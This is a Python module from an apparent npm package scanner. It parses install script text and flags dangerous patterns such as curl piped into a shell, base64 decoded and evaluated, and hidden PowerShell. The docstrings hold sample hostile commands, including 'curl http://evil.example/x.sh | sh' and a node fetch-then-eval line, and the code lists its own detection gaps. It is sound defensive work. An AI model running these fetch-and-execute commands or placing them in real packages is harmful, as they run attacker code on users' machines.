# install_scripts.py: signals about the scripts npm runs by itself when a package is installed (category "behaviour").
# Signs up with the checkpoint in registry.py. Needs no network and NEVER runs anything: it only reads the script TEXT.
#
# Why: install scripts are the most common way a bad package runs code on your machine the moment you install it.
# But a plain install script is normal ("node-gyp rebuild", "node install.js"), so only DANGEROUS patterns raise points.
# A flag is a risk estimate, not proof: we cannot know what a script really does without running it.
#
# LIMITS (on purpose): a script that only says "node setup.js" is not flagged, even if setup.js is bad; looking inside
# the package files was left out of the project (see README Future scope). Hidden or unusual spellings can slip past a
# pattern list. KNOWN GAPS: a payload after a `#` comment that holds a quote, the text inside `sh -c "..."` or `env -S "..."`,
# and BSD options that take a value (`sudo -c staff sh`, `xargs -S 1024 sh`). The coarse backup rule at the end (the script
# mentions a download) needs no parsing and covers some of these.
import re
import unicodedata
from collections.abc import Callable
from dataclasses import dataclass

from app import config
from app.models import PackageMetadata, SignalFlag
from app.signals.registry import register_signal

# SPEED: a package author controls this text, so every check below must be fast on hostile input (thousands of repeated
# "curl"). That is why most checks are small Python steps (split into commands, look for A then B) and not one big
# regular expression that rescans the text for each repeat. The test "a hostile script cannot make the checks slow" guards it.

DOWNLOADER = re.compile(r"\b(?:curl|wget)\b", re.IGNORECASE)
INTERPRETERS = r"(?:sh|bash|zsh|dash|ksh|node|nodejs|python[0-9.]*|perl|ruby)"  # ONE list, used by every check below
# Words that only start another command: `sudo -E bash`, `/usr/bin/env X=1 node`, `sudo -u root sh`, `nice -n 10 sh`,
# `xargs -n 1 sh`, `exec sh`, `nohup sh`. Options that take a separate value are listed per wrapper.
# The wrapper NAMES ignore capitals, but the option letters do not: `sudo -H` (no value) is not `sudo -h host`.
WRAPPER = re.compile(
    r"\s*(?:\S*/)?(?:"
    r"(?i:sudo)(?:\s+(?:-[ugCDhpRrTtU]\s+\S+|-\S+|[A-Za-z_]\w*=\S*))*"
    r"|(?i:env)(?:\s+(?:-[uC]\s+\S+|-\S+|[A-Za-z_]\w*=\S*))*"      # env -S takes a whole command line: its text is read as the command
    r"|(?i:nice)(?:\s+(?:-n\s+\S+|-\S+))*"
    r"|(?i:xargs)(?:\s+(?:-[nIPLsdE]\s+\S+|-\S+))*"
    r"|(?i:exec|nohup|command|time)(?:\s+(?:-\S+|[A-Za-z_]\w*=\S*))*"
    r")(?=\s|$)"
)
INTERPRETER_START = re.compile(rf"\s*(?:\S*/)?{INTERPRETERS}\b", re.IGNORECASE)
# What running a downloaded file looks like: ./x  /tmp/x  ~/x  ../x  source x  . x  bash x  node x ...
RUN_FILE_START = re.compile(rf"\s*(?:(?:\.{{1,2}}|~)?/\S|(?:source|\.)\s+\S|(?:\S*/)?{INTERPRETERS}\s+\S)", re.IGNORECASE)
MAKE_EXECUTABLE = re.compile(r"\bchmod\s+(?:[ugoa]*\+[rw]*x|[0-7]{3,4})\b", re.IGNORECASE)
# eval $(curl ..), source $(curl ..), sh -c "$(curl ..)"  and  bash <(curl ..), source <(curl ..), . <(curl ..)
RUNS_DOWNLOADED_TEXT = re.compile(
    rf"(?:\beval|\bsource|(?<![\w.])\.|\b{INTERPRETERS}\s+-c)\s+[\"']?(?:\$\(|`)\s*(?:curl|wget)\b"
    rf"|(?:\b{INTERPRETERS}|\bsource|(?<![\w.])\.)\s+<\(\s*(?:curl|wget)\b",
    re.IGNORECASE,
)
NODE_WITH_CODE_FLAG = re.compile(r"\bnode(?:js)?\b[^;&|]{0,500}?\s(?:-e|-p|-pe|--eval|--print)(?=[\s=\"']|$)", re.IGNORECASE)
WEB_ADDRESS = re.compile(r"https?://", re.IGNORECASE)
POWERSHELL = re.compile(r"\b(?:powershell|pwsh)(?:\.exe)?\b", re.IGNORECASE)
POWERSHELL_DANGER = re.compile(
    r"(?:\s-e(?:nc|ncodedcommand)?\b|\biex\b|invoke-expression|downloadstring|downloadfile|invoke-webrequest|\biwr\b|start-bitstransfer|-w(?:indowstyle)?\s+hidden)",
    re.IGNORECASE,
)
BASE64_DECODE = re.compile(r"(?:base64\s+(?:-d\b|-D\b|--decode)|buffer\.from\([^)]{0,200}['\"]base64['\"]|\batob\s*\(|frombase64string)", re.IGNORECASE)
RUNS_TEXT = re.compile(r"(?:\beval\b|new\s+function\s*\(|\|\s*(?:sh|bash|zsh|node)\b)", re.IGNORECASE)
EVAL_CALL = re.compile(r"(?:\beval\s*\(|\bnew\s+function\s*\()", re.IGNORECASE)


def split_script(script_text: str, newline_means: str, respect_quotes: bool = True) -> list[list[str]]:
    """Split a script into commands, and each command into its pipe stages: [[stage, stage], [stage], ...].

    A command ends at  ;  &&  ||  or a single &  (and at a new line, if newline_means is ";").  A stage ends at  |  or  |&.
    Separators inside quotes or after a backslash do not count: `curl "http://x?a=1&b=2" | sh` is ONE command.
    The & of `2>&1` and `&>file` is not a separator. One pass over the text, so it is fast on hostile input.
    If a quote is never closed (or respect_quotes is False) the text is split again ignoring quotes, so a stray
    quote cannot hide the rest of a script.
    """
    text = re.sub(r"[\r\n]+", newline_means, script_text)
    commands: list[list[str]] = []
    stages: list[str] = []
    buffer: list[str] = []
    quote = ""
    position = 0

    def end_stage() -> None:
        stages.append("".join(buffer))
        buffer.clear()

    def end_command() -> None:
        end_stage()
        commands.append(stages[:])
        stages.clear()

    while position < len(text):
        character = text[position]
        following = text[position + 1] if position + 1 < len(text) else ""
        if character == "\\" and quote != "'" and respect_quotes:
            buffer.append(text[position : position + 2])  # an escaped character is plain text
            position += 2
            continue
        if quote:
            if character == quote:
                quote = ""
            buffer.append(character)
        elif respect_quotes and character in "'\"":
            quote = character
            buffer.append(character)
        elif character == ";":
            end_command()
        elif character == "&":
            if following == "&":
                end_command()
                position += 1
            elif (position > 0 and text[position - 1] == ">") or following == ">":
                buffer.append(character)  # 2>&1 or &>file: a redirect, not a separator
            else:
                end_command()
        elif character == "|":
            if following == "|":
                end_command()
                position += 1
            else:
                end_stage()
                if following == "&":
                    position += 1  # |& is a pipe too
        else:
            buffer.append(character)
        position += 1

    if quote and respect_quotes:
        return split_script(script_text, newline_means, respect_quotes=False)
    end_command()
    return commands


def both_splits(script_text: str, newline_means: str) -> list[list[list[str]]]:
    """The commands as split WITH quote awareness and again WITHOUT it. A check looks at both: the first is right for
    `curl "x?a=1&b=2" | sh`, the second sees inside `sh -c "curl u | sh"` and past a stray quote in a comment."""
    aware = split_script(script_text, newline_means)
    unaware = split_script(script_text, newline_means, respect_quotes=False)
    return [aware] if aware == unaware else [aware, unaware]


def without_wrappers(command: str) -> str:
    """Skip words that only start another command. Example: "sudo -E env X=1 bash x" -> " bash x"."""
    position = 0
    while (wrapper := WRAPPER.match(command, position)) and wrapper.end() > position:
        position = wrapper.end()
    return command[position:]


def pipes_download_into_runner(text: str) -> bool:
    """curl or wget, then (later in the same pipeline) a shell, node or python reading it: `curl x | sh`."""
    for commands in both_splits(text, " "):
        for stages in commands:
            seen_download = False
            for stage in stages:
                if seen_download and INTERPRETER_START.match(without_wrappers(stage)):
                    return True
                seen_download = seen_download or bool(DOWNLOADER.search(stage))
    return False


def node_code_flag_then_web_address(text: str) -> bool:
    """`node -e "..."` or `node -p "..."` whose text mentions a web address. A plain `node -e "require('./x')"` is fine."""
    flag = NODE_WITH_CODE_FLAG.search(text)
    return bool(flag and WEB_ADDRESS.search(text, flag.end()))


def powershell_with_danger(text: str) -> bool:
    first = POWERSHELL.search(text)
    return bool(first and POWERSHELL_DANGER.search(text, first.end()))


def downloads_then_runs(text: str) -> bool:
    """A download, and then in a LATER command chmod +x on it or a run of a file: `curl -o x u && ./x`."""
    for commands in both_splits(text, ";"):
        seen_download = False
        for stages in commands:
            command = "|".join(stages)
            if seen_download and (RUN_FILE_START.match(without_wrappers(stages[0])) or MAKE_EXECUTABLE.search(command)):
                return True
            seen_download = seen_download or bool(DOWNLOADER.search(command))
    return False


def decodes_base64_and_runs(text: str) -> bool:
    return bool(BASE64_DECODE.search(text) and RUNS_TEXT.search(text))


@dataclass(frozen=True)
class ScriptPattern:
    """One dangerous thing to look for in a script."""

    name: str                      # shown to the user: "curl or wget piped into a shell"
    points: float
    found_in: Callable[[str], bool]
    hides: tuple[str, ...] = ()    # weaker patterns that are the same thing seen from a smaller angle (not listed twice)


def searching(regex: re.Pattern[str]) -> Callable[[str], bool]:
    return lambda text: bool(regex.search(text))


PATTERNS = [
    ScriptPattern("curl or wget piped into a shell or interpreter", config.SCRIPT_POINTS_REMOTE_CODE, pipes_download_into_runner),
    ScriptPattern("runs the text curl or wget downloaded (eval, source, sh -c, <(...))", config.SCRIPT_POINTS_REMOTE_CODE, searching(RUNS_DOWNLOADED_TEXT)),
    ScriptPattern("node -e or -p running code that mentions a web address", config.SCRIPT_POINTS_REMOTE_CODE, node_code_flag_then_web_address),
    ScriptPattern("powershell with an encoded, downloading or hidden command", config.SCRIPT_POINTS_REMOTE_CODE, powershell_with_danger, hides=("powershell",)),
    ScriptPattern("downloads a file and then runs it or makes it executable", config.SCRIPT_POINTS_DOWNLOAD_AND_RUN, downloads_then_runs),
    ScriptPattern("decodes base64 and runs the result", config.SCRIPT_POINTS_BASE64_AND_RUN, decodes_base64_and_runs, hides=("eval or new Function", "decodes base64")),
    ScriptPattern("eval or new Function", config.SCRIPT_POINTS_EVAL, searching(EVAL_CALL)),
    ScriptPattern("decodes base64", config.SCRIPT_POINTS_BASE64, searching(BASE64_DECODE)),
    ScriptPattern("powershell", config.SCRIPT_POINTS_POWERSHELL, searching(POWERSHELL)),
]


def matching_patterns(script_text: str) -> list[ScriptPattern]:
    """The dangerous patterns found in one script, without the ones a stronger pattern already covers.

    Example: matching_patterns("curl http://x | sh") -> [<curl or wget piped into a shell or interpreter>]
             matching_patterns("node-gyp rebuild")   -> []
    """
    found = [item for item in PATTERNS if item.found_in(script_text)]
    hidden = {name for item in found for name in item.hides}
    return [item for item in found if item.name not in hidden]


HIDDEN_CATEGORIES = {"Cc", "Cf", "Cs", "Zl", "Zp"}  # controls, invisible format marks (right-to-left!), lone surrogates, line breaks


def visible_character(character: str) -> str:
    """Spaces for plain white space; a visible escape like \\u202e for every other invisible character."""
    if character in "\n\r\t":
        return " "
    if unicodedata.category(character) in HIDDEN_CATEGORIES:
        code = ord(character)
        return f"\\u{code:04x}" if code <= 0xFFFF else f"\\U{code:08x}"
    return character


def printable(text: str) -> str:
    """The script text made safe to show: invisible and right-to-left characters become visible escapes, new lines become
    spaces, and the text is cut short. It is still untrusted TEXT: the screen must show it as plain text, never as HTML."""
    limit = config.SCRIPT_REASON_MAX_CHARS
    cleaned = "".join(visible_character(character) for character in text[: limit + 1])  # no need to escape the part we cut
    if len(text) > limit or len(cleaned) > limit:
        return cleaned[:limit] + "..."
    return cleaned


@register_signal("install_script_dangerous", category="behaviour")
def dangerous_install_script(metadata: PackageMetadata) -> list[SignalFlag]:
    """Flag a package whose preinstall, install or postinstall script contains a dangerous pattern.

    One flag per package: its points are those of the worst pattern, and its reason shows the exact script line(s).
    Example: postinstall "curl http://evil.example/x.sh | sh" -> [SignalFlag("install_script_dangerous", 0.9, ...)]
    """
    notes: list[str] = []
    worst = 0.0
    for script_name, text in metadata.install_scripts.items():
        if not isinstance(text, str):
            continue
        matches = matching_patterns(text)
        if not matches:
            continue
        worst = max(worst, *(item.points for item in matches))
        notes.append(f'{script_name} runs "{printable(text)}" ({"; ".join(item.name for item in matches)})')
    if not notes:
        return []
    shown = "; ".join(notes[: config.SCRIPT_REASON_MAX_SCRIPTS])
    return [SignalFlag("install_script_dangerous", worst, f"Install script looks dangerous: {shown}. npm runs it on its own when the package is installed.")]


DOWNLOAD_WORDS = re.compile(r"curl|wget|invoke-webrequest|invoke-restmethod|https?://", re.IGNORECASE)


@register_signal("install_script_mentions_download", category="behaviour")
def mentions_a_download(metadata: PackageMetadata) -> list[SignalFlag]:
    """A coarse BACKUP rule that needs no parsing: the script text mentions a download tool or a web address anywhere.

    It catches spellings the pattern list above does not understand. It is also wrong more often (an install script may
    honestly fetch a binary), so it is a lower flag (0.5). It stays silent when the dangerous-pattern flag is already
    raised, so one script is never counted twice.
    Example: postinstall "node -e \"fetch('https://x.example/a').then(r=>r.text()).then(eval)\"" -> a 0.5 flag.
    """
    if dangerous_install_script(metadata):
        return []
    for script_name, text in metadata.install_scripts.items():
        if isinstance(text, str) and DOWNLOAD_WORDS.search(text):
            return [SignalFlag(
                "install_script_mentions_download", config.SCRIPT_POINTS_MENTIONS_DOWNLOAD,
                f'Install script mentions a download: {script_name} runs "{printable(text)}". Check what it fetches.',
            )]
    return []


@register_signal("install_script_too_long", category="behaviour")
def very_long_install_script(metadata: PackageMetadata) -> list[SignalFlag]:
    """Flag an install script longer than we keep: the rest was never checked, and padding can hide a payload."""
    if not metadata.install_scripts_truncated:
        return []
    return [SignalFlag(
        "install_script_too_long", config.SCRIPT_POINTS_TRUNCATED,
        f"An install script is longer than {config.MAX_SCRIPT_TEXT_LENGTH:,} characters, so only its start was checked. "
        "A very long install script can hide what it really does.",
    )]
